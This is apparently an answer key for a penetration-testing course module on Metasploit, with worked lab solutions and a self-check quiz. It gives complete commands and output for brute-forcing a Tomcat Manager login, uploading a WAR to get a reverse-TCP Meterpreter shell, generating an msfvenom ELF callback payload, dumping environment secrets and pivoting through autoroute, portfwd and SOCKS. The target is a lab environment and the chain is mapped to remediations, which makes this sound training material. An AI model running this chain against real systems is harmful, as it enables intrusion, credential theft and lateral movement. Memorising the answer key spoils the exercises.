# Answers: The Metasploit Framework — worked solutions and quiz

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 16 · Level 200 (OSCP)

Worked solutions for every lab exercise, then a self-check quiz. All commands run from the attacker
after `docker exec -it pen200-m16-kali bash`, with the tooling installed per the lab setup
(`apt-get install -y metasploit-framework nmap curl`). From Kali the first target is `appserver.lab:8080`;
`internal.lab` is reachable only after you pivot. Every credential and flag below is a **synthetic lab
constant** — try each exercise before reading on.

Two values you must fill in from your own range (they vary per Docker install):

- `LHOST` = your Kali container's frontend IP — `ip -4 addr show eth0` (e.g. `172.18.0.2`).
- `<internal-ip>` = the backend IP of `pen200-m16-internal`, which you discover in Exercise 6 (e.g.
  `172.19.0.3`). You can also target it by the IP the port scan finds.

**Flag summary (for self-checking):**

| Ex. | Source | How recovered | Flag |
|-----|--------|---------------|------|
| 4 | `/opt/flags/user.txt` on appserver | Meterpreter `cat`/`download` | `PEN200-M16-USER{tomcat_mgr_upload_rce}` |
| 4 | `$PEN200_M16_POST_FLAG` on appserver | `post/multi/gather/env` | `PEN200-M16-POST{env_dump_via_post_module}` |
| 6 | `http://<internal>/flag.txt` | pivot (`autoroute` + `portfwd`/SOCKS) | `PEN200-M16-PIVOT{routed_through_appserver}` |

Credentials recovered in Exercise 2: **`admin : tomcat`**.

---

## Exercise 1 — Framework setup and reconnaissance

Start the database and console, make a workspace, scan into the DB:

```bash
msfdb init
msfconsole -q
```
```
msf6 > db_status
[*] Connected to msf. Connection type: postgresql.
msf6 > workspace -a pen200-m16
msf6 > db_nmap -sV appserver.lab -p 8080
[*] Nmap: 8080/tcp open  http  Apache Tomcat (or "http-proxy" + Coyote, depending on probe)
msf6 > services
Services
========
host          port  proto  name  state  info
----          ----  -----  ----  -----  ----
<appserver>   8080  tcp    http  open   Apache Tomcat ...
msf6 > search tomcat_mgr
   0  auxiliary/scanner/http/tomcat_mgr_login
   1  exploit/multi/http/tomcat_mgr_deploy
   2  exploit/multi/http/tomcat_mgr_upload
msf6 > info exploit/multi/http/tomcat_mgr_upload
...  Rank: Excellent  ...
```

**Reasoning.** `db_status` must say *Connected* or nothing gets recorded. `db_nmap` is Nmap with its
output filed into the workspace, so `hosts`/`services` can query it later. `search tomcat_mgr` surfaces
both the login auxiliary (Exercise 2) and the upload exploit (Exercise 3); `info` confirms the exploit
is `Excellent` rank — reliable and safe to run. Record the workspace name, the `services` row, both
module paths, and the rank.

Dead end worth knowing: if `db_status` says *not connected*, run `msfdb init` (or
`systemctl start postgresql`) **before** launching the console; connecting afterward needs `db_connect`
and is fiddlier.

## Exercise 2 — Auxiliary module: brute-force the Manager login

```
msf6 > use auxiliary/scanner/http/tomcat_mgr_login
msf6 auxiliary(.../tomcat_mgr_login) > set RHOSTS appserver.lab
msf6 auxiliary(.../tomcat_mgr_login) > set RPORT 8080
msf6 auxiliary(.../tomcat_mgr_login) > set USER_FILE /opt/wordlists/users.txt
msf6 auxiliary(.../tomcat_mgr_login) > set PASS_FILE /opt/wordlists/passwords.txt
msf6 auxiliary(.../tomcat_mgr_login) > set STOP_ON_SUCCESS true
msf6 auxiliary(.../tomcat_mgr_login) > run
```
```
[-] appserver.lab:8080 - LOGIN FAILED: admin:admin ...
[+] appserver.lab:8080 - Login Successful: admin:tomcat
[*] Scanned 1 of 1 hosts (100% complete)
```

**Reasoning.** `show options` marks `RHOSTS` as required; `RPORT` defaults to 80, so you must set 8080.
`USER_FILE`/`PASS_FILE` point at the provided lists (the module also has a built-in default list, but
setting your own is the point of the exercise). `STOP_ON_SUCCESS` halts after the first hit so you do
not keep hammering. The module submits HTTP Basic auth to `/manager/html` with each pair; `admin:tomcat`
succeeds. Record the options and `admin:tomcat`.

Dead end: `BLANK_PASSWORDS`/`USER_AS_PASS` can add noise; leave them default here. If every attempt
"fails" with a connection error, you set `RPORT` wrong (80) or `SSL true` — the lab is plain HTTP on 8080.

## Exercise 3 — Exploit module: land a Meterpreter session

```
msf6 > use exploit/multi/http/tomcat_mgr_upload
msf6 exploit(.../tomcat_mgr_upload) > set RHOSTS appserver.lab
msf6 exploit(.../tomcat_mgr_upload) > set RPORT 8080
msf6 exploit(.../tomcat_mgr_upload) > set HttpUsername admin
msf6 exploit(.../tomcat_mgr_upload) > set HttpPassword tomcat
msf6 exploit(.../tomcat_mgr_upload) > set payload java/meterpreter/reverse_tcp
msf6 exploit(.../tomcat_mgr_upload) > set LHOST <LHOST>      # your kali frontend IP
msf6 exploit(.../tomcat_mgr_upload) > set LPORT 4444
msf6 exploit(.../tomcat_mgr_upload) > show options
msf6 exploit(.../tomcat_mgr_upload) > run
```
```
[*] Started reverse TCP handler on <LHOST>:4444
[*] Retrieving session ID and CSRF token...
[*] Uploading and deploying <random>...
[*] Executing <random>...
[*] Sending stage (57971 bytes) to <appserver-ip>
[*] Meterpreter session 1 opened (<LHOST>:4444 -> <appserver-ip>:xxxxx)

meterpreter > getuid
Server username: tomcat     (the service account; e.g. "tomcat" or the container user)
meterpreter > sysinfo
Computer    : appserver
OS          : Linux ...
Meterpreter : java/linux
```

**Reasoning.** The exploit authenticates with the Exercise-2 creds, uploads a WAR containing the Java
Meterpreter, and triggers it. The payload is `java/meterpreter/reverse_tcp` because the Manager runs
Java apps — a Java payload is what executes. It is a **reverse** payload: the target dials back to
`LHOST:LPORT`, which works because the app server can reach Kali on the frontend network (a *bind*
payload would require Kali to connect *in* to the target, unnecessary here and often blocked in the
real world). `show options` before `run` catches a blank `LHOST` — the single most common failure.

`sessions -l` confirms the session; `background` (or Ctrl-Z) returns you to the console; `sessions -i 1`
re-enters it.

Dead ends: a blank/wrong `LHOST` gives "handler failed to bind" or a session that never calls back.
Wrong creds give a 401 and no deploy. If the WAR deploys but no session opens, `LHOST` points at an
interface the target cannot route to — set it to Kali's frontend IP.

## Exercise 4 — Post-exploitation: file flag and a post module

File flag, from the Meterpreter prompt:

```
meterpreter > cat /opt/flags/user.txt
PEN200-M16-USER{tomcat_mgr_upload_rce}
meterpreter > download /opt/flags/user.txt
[*] downloaded  : /opt/flags/user.txt -> user.txt
```

Environment-variable flag, via a post module:

```
meterpreter > getenv PEN200_M16_POST_FLAG          # the manual way
Environment Variable
PEN200_M16_POST_FLAG=PEN200-M16-POST{env_dump_via_post_module}

meterpreter > background
msf6 > use post/multi/gather/env
msf6 post(multi/gather/env) > set SESSION 1
msf6 post(multi/gather/env) > run
```
```
[+] PEN200_M16_POST_FLAG=PEN200-M16-POST{env_dump_via_post_module}
[+] ... (other environment variables) ...
```

**Reasoning.** `cat`/`download` use Meterpreter's filesystem primitives — no need to drop to a shell.
The post module runs *through* the session you point it at with `set SESSION 1`; `post/multi/gather/env`
enumerates the compromised process's environment, where the Dockerfile planted the flag via `ENV`.
Record both flags and the commands. `getenv NAME` is the manual equivalent of the post module for a
single variable.

Dead end: if `post/multi/gather/env` errors on `SESSION`, you backgrounded the wrong/no session — check
`sessions -l` for the id. On a native (non-Java) Meterpreter the same module works identically.

## Exercise 5 — msfvenom and multi/handler

Generate the standalone payload (run in a second Kali shell, or `exit -y` a session's shell):

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp \
         LHOST=<LHOST> LPORT=5555 \
         -f elf -o /tmp/update.elf
```
```
Payload size: 130 bytes
Final size of elf file: 250 bytes
Saved as: /tmp/update.elf
```

Start a matching handler (in msfconsole), backgrounded:

```
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload linux/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST <LHOST>
msf6 exploit(multi/handler) > set LPORT 5555
msf6 exploit(multi/handler) > run -j
[*] Started reverse TCP handler on <LHOST>:5555
```

Deliver and run the ELF on the app server **through session 1**:

```
msf6 > sessions -i 1
meterpreter > cd /tmp
meterpreter > upload /tmp/update.elf /tmp/update.elf
meterpreter > shell
chmod +x /tmp/update.elf && /tmp/update.elf &
```
```
[*] Sending stage (3045380 bytes) to <appserver-ip>
[*] Meterpreter session 2 opened (<LHOST>:5555 -> <appserver-ip>:yyyyy)
msf6 > sessions -l
  1  meterpreter java/linux   ...
  2  meterpreter x64/linux    ...
```

**Reasoning.** `msfvenom` builds the exact payload the console would, as a runnable ELF. The handler's
`PAYLOAD`/`LHOST`/`LPORT` must match the ELF's **exactly** — here `linux/x64/meterpreter/reverse_tcp`
and port 5555 — or the callback is refused or the session dies on stage transfer. `run -j` backgrounds
the listener so you can keep driving session 1. Delivering through the existing session keeps everything
local and legal. Record the full `msfvenom` command and handler config.

Dead ends: using `linux/x64/shell_reverse_tcp` for the ELF but `.../meterpreter/reverse_tcp` on the
handler (single vs staged / different stage) → no usable session. A busy LPORT already in use by the
Exercise-3 handler → "failed to bind"; pick a free port. Forgetting `chmod +x` → "Permission denied".

## Exercise 6 — Pivot to the internal host with Metasploit routes

Prove `internal` is unreachable directly:

```bash
# from the kali *host shell* (not meterpreter):
curl -m 3 http://internal.lab/            # hangs/fails: no route, not on backend net
```

Add a route through the session and find the host:

```
msf6 > sessions -i 1
meterpreter > run autoroute -s 172.19.0.0/24    # use YOUR backend subnet (see note below)
meterpreter > run autoroute -p
    Active Routing Table
    ====================
       Subnet         Netmask         Gateway
       172.19.0.0     255.255.255.0   Session 1
meterpreter > background
msf6 > use auxiliary/scanner/portscan/tcp
msf6 auxiliary(scanner/portscan/tcp) > set RHOSTS 172.19.0.3
msf6 auxiliary(scanner/portscan/tcp) > set PORTS 22,80,443
msf6 auxiliary(scanner/portscan/tcp) > run
[+] 172.19.0.3:80 - TCP OPEN
```

> **Finding the subnet/IP.** From session 1: `meterpreter > ipconfig` (or `shell` then `ip -4 addr`)
> shows the app server's *backend* interface, e.g. `172.19.0.x/24` — route that `/24`. The internal
> host is another address on it; the port scan (or `getent hosts internal` / `cat /etc/hosts` via the
> session's shell) reveals it. Docker usually assigns `.2`/`.3`; your numbers may differ.

Read the flag with `portfwd` (simplest):

```
msf6 > sessions -i 1
meterpreter > portfwd add -l 8081 -p 80 -r 172.19.0.3
meterpreter > background
# from the kali *host shell*:
curl http://127.0.0.1:8081/flag.txt
PEN200-M16-PIVOT{routed_through_appserver}
```

Or with the SOCKS proxy for whole-tool access:

```
msf6 > use auxiliary/server/socks_proxy
msf6 auxiliary(server/socks_proxy) > set SRVHOST 127.0.0.1
msf6 auxiliary(server/socks_proxy) > set SRVPORT 1080
msf6 auxiliary(server/socks_proxy) > set VERSION 5
msf6 auxiliary(server/socks_proxy) > run -j
# ensure /etc/proxychains4.conf ends with:  socks5  127.0.0.1 1080
# (the autoroute from above must still be active)
proxychains curl http://172.19.0.3/flag.txt
PEN200-M16-PIVOT{routed_through_appserver}
```

**Reasoning.** `autoroute` installs a route so Metasploit *modules* relay traffic for the backend subnet
through session 1 — which is why the port scanner can now see `172.19.0.3:80`. But that route lives
inside the framework: `curl` on your host still cannot use it. `portfwd` tunnels one port out to Kali's
loopback so `curl 127.0.0.1:8081` reaches the internal host; the SOCKS proxy exposes the whole route to
any `proxychains`-wrapped tool. Either way you read `PEN200-M16-PIVOT{...}` through the pivot. Record the
route (`autoroute -p`), the discovered IP/port, and the exact command that read the flag.

Dead ends: `curl http://172.19.0.3/...` directly from the host (no proxy, no portfwd) fails — the route
is framework-only. Routing the wrong subnet (e.g. the *frontend* `/24`) finds nothing; route the
backend interface's subnet. If `proxychains` returns a connection error, the SOCKS job or the autoroute
is not active (`jobs -l`, `route print`).

## Exercise 7 — Capstone: full chain, unaided

Reset and re-run the whole workflow from clean:

```bash
./teardown.sh && ./setup.sh
docker exec -it pen200-m16-kali bash
```

Clean command trail (fill in your own `LHOST`/subnet/IP):

```
msfdb init; msfconsole -q
db_nmap -sV appserver.lab -p 8080
use auxiliary/scanner/http/tomcat_mgr_login
  set RHOSTS appserver.lab; set RPORT 8080
  set USER_FILE /opt/wordlists/users.txt; set PASS_FILE /opt/wordlists/passwords.txt
  set STOP_ON_SUCCESS true; run                       # -> admin:tomcat
use exploit/multi/http/tomcat_mgr_upload
  set RHOSTS appserver.lab; set RPORT 8080
  set HttpUsername admin; set HttpPassword tomcat
  set payload java/meterpreter/reverse_tcp
  set LHOST <LHOST>; set LPORT 4444; run              # -> session 1
sessions -i 1
  cat /opt/flags/user.txt                             # -> PEN200-M16-USER{...}
  getenv PEN200_M16_POST_FLAG
  background
use post/multi/gather/env; set SESSION 1; run         # -> PEN200-M16-POST{...}
# msfvenom (separate shell):
#   msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=5555 -f elf -o /tmp/update.elf
use exploit/multi/handler
  set payload linux/x64/meterpreter/reverse_tcp; set LHOST <LHOST>; set LPORT 5555; run -j
sessions -i 1
  upload /tmp/update.elf /tmp/update.elf
  shell -> chmod +x /tmp/update.elf && /tmp/update.elf &   # -> session 2
  background
sessions -i 1
  run autoroute -s <backend>/24
  portfwd add -l 8081 -p 80 -r <internal-ip>
  background
# host shell:  curl http://127.0.0.1:8081/flag.txt    # -> PEN200-M16-PIVOT{...}
```

**Stage → ATT&CK → remediation summary** (the deliverable):

| Stage | Metasploit | ATT&CK | Remediation |
|-------|-----------|--------|-------------|
| Brute Manager login | `auxiliary/.../tomcat_mgr_login` | T1110 Brute Force | Strong unique creds, lockout/rate-limit (Module 12) |
| Deploy WAR -> RCE | `exploit/.../tomcat_mgr_upload` | T1190 Exploit Public-Facing App | Don't expose/deploy Manager; `RemoteAddrValve`; patch |
| Meterpreter callback | `java/meterpreter/reverse_tcp` | T1059 Command/Scripting Interpreter | Least-privilege service account; egress filtering |
| Post gather | `post/multi/gather/env` | T1552 Unsecured Credentials | No secrets in env/config; monitor |
| msfvenom + handler | `multi/handler` | T1105 Ingress Tool Transfer | Default-deny outbound; block unknown binaries |
| Route + portfwd/SOCKS | `autoroute`, `portfwd`, `socks_proxy` | T1090 Proxy / T1572 Protocol Tunneling | Segmentation; alert on server-initiated east-west traffic |

- **Success condition recap:** all three flags from a clean range, plus the table above with at least
  the public-facing-app, command-execution and proxy/tunnelling techniques and one remediation each.

## Self-check quiz

1. What is the difference between an **exploit** module and an **auxiliary** module, and which one
   carries a payload?
2. How do you tell a **single (stageless)** payload from a **staged** one just by reading its name?
   Give an example of each.
3. Why did Exercise 3 use a **reverse** payload rather than a bind payload, and what does `LHOST`
   actually mean?
4. What must be true about the `multi/handler` payload relative to the `msfvenom`-generated payload,
   and what happens if they disagree?
5. In Exercise 4, what does `set SESSION 1` do for a post module, and where did the
   `PEN200-M16-POST{...}` flag physically live on the target?
6. After `run autoroute -s <subnet>`, why can a Metasploit port-scan module reach the internal host but
   `curl` on your Kali host still cannot?
7. Name two ways to bring the pivoted internal service to a host-level tool, and the Module 15 manual
   technique each is equivalent to.
8. `setg LHOST 172.18.0.2` vs `set LHOST 172.18.0.2` — what is the difference and what risk does the
   first one carry across modules?
9. Why is a Metasploit **encoder** (e.g. `shikata_ga_nai`) *not* a reliable way to bypass modern AV/EDR?
10. On the OSCP exam, what are the Metasploit usage limits, and which two components are always allowed?

### Answers

1. An **exploit** abuses a vulnerability to execute code and **needs a payload** to do anything useful.
   An **auxiliary** module (scanners, brute-forcers, fuzzers, servers) carries **no payload** — it
   gathers information or performs an action but does not open a session by itself.
2. A **slash** before the transport means **staged** (`windows/meterpreter/reverse_tcp`,
   `linux/x64/shell/reverse_tcp`); an **underscore** means **single/stageless**
   (`windows/shell_reverse_tcp`, `linux/x64/meterpreter_reverse_tcp`). Staged sends a small stager that
   downloads the stage; a single is one self-contained blob.
3. The target can reach the attacker but not necessarily vice-versa (NAT/firewalls block inbound), so a
   **reverse** payload has the target dial back out. **`LHOST`** is the address the *target* uses to
   reach *you* — your Kali frontend IP here — not necessarily your "primary" interface.
4. They must be **identical** — same payload, same single-vs-staged shape, same `LPORT`. If they
   disagree the callback is refused or the session dies during stage transfer (a staged handler expects
   to serve a stage the single/other payload never requests).
5. `set SESSION 1` tells the post module to run **through session 1**, inheriting that access. The flag
   lived in the compromised Tomcat process's **environment** (the Dockerfile set
   `ENV PEN200_M16_POST_FLAG=...`), which `post/multi/gather/env` dumps.
6. `autoroute` installs the route in **Metasploit's internal router**, so only framework traffic
   (modules, Meterpreter) is relayed through the session. Host programs like `curl` are not aware of
   that route; you must expose it with `portfwd` or a SOCKS proxy first.
7. **`portfwd`** forwards one port to Kali loopback (≈ SSH local port-forward / `chisel` single port);
   the **`socks_proxy` auxiliary + `proxychains`** exposes the whole route (≈ SSH dynamic `-D` SOCKS /
   `chisel` SOCKS) to any socket tool.
8. `set` sets the option for the **current module only**; `setg` sets it **globally** so every
   subsequently-used module inherits it. `setg` is convenient for `LHOST` but **leaks** stale values
   into later modules/engagements — use `unsetg` and re-check `show options` after each `use`.
9. Encoders change the payload's bytes but leave a **recognisable decoder stub**, and the decoded
   payload is the same well-known code in memory. Modern AV/EDR signature the stub and inspect memory
   and behaviour, so encoding defeats only naive byte-signatures (its real use is bad-character
   avoidance). Real evasion needs the techniques in Module 11.
10. On the OSCP exam you may use the **full Metasploit feature set on only one** target machine;
    elsewhere Metasploit modules are restricted. **`msfvenom`** and **`multi/handler`** are allowed
    everywhere, which is why building payloads and catching them by hand is the habit to drill.
